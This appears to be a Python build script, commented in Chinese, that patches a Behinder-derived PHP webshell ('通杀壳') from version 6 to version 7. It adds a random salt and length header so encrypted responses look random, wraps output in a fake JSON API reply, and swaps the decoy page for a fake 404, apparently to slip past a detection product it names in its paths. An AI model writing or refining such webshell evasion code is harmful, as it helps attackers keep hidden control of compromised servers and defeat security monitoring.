# -*- coding: utf-8 -*-
"""生成 PHP 通杀壳 v7：基于 v6
   v7 变更：
   1) 响应结构改为 [8字节随机盐][4字节长度头 N][hex(输出)][随机填充]
      - 长度头替代终止符（客户端读长度截断，无"终止符恰好是 hex"风险）
      - 8 字节随机盐让首块彻底随机（解决 v6 同输出首块恒定）
   2) JSON 增加 "ver":2（客户端据此选择恢复算法；v6/v5 无 ver 走旧逻辑）
   3) 诱饵页改为 404 Not Found（比目录页更自然）
"""
import os

SRC = r"D:/冰蝎二开/downloads/dshield-tests/a-round2f/a_round2_v6.php"
DST_DIR = r"D:/冰蝎二开/downloads/dshield-tests/a-round2g"
DST = os.path.join(DST_DIR, "a_round2_v7.php")
os.makedirs(DST_DIR, exist_ok=True)

lines = open(SRC, encoding="utf-8").read().split("\n")
out = []
for ln in lines:
    s = ln.strip()
    if s.startswith("$tc='';while($tc==='')"):
        out.append("\t$hx=bhx($ob);")
        out.append("\t$t=random_bytes(8).pack('N',strlen($hx)).$hx;")
        continue
    if s.startswith("$t=bhx($ob).$tc.random_bytes(random_int(0,15));"):
        continue
    if s.startswith("$t=$t.random_bytes(16-(strlen($t)%16));"):
        out.append("\t$t=$t.random_bytes(16-(strlen($t)%16));")
        continue
    if "Content-Type: application/json" in s:
        out.append("\theader('Content-Type: application/json; charset=utf-8');")
        continue
    if s.startswith("echo '{\"code\":0,\"msg\":\"ok\""):
        out.append("\techo '{\"code\":0,\"ver\":2,\"msg\":\"ok\",\"data\":\"'.bhx(pd7r($t,$kx8hb)).'\"}';")
        continue
    if "Index of /" in s and "DOCTYPE" in s:
        out.append("\techo '<!DOCTYPE html><html><head><meta charset=\"utf-8\"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';")
        continue
    out.append(ln)

text = "\n".join(out)
if not text.endswith("\n"):
    text += "\n"
open(DST, "w", encoding="utf-8", newline="\n").write(text)
print("WROTE", DST, len(text), "bytes")
print("---- tail ----")
print("\n".join(text.split("\n")[-12:]))
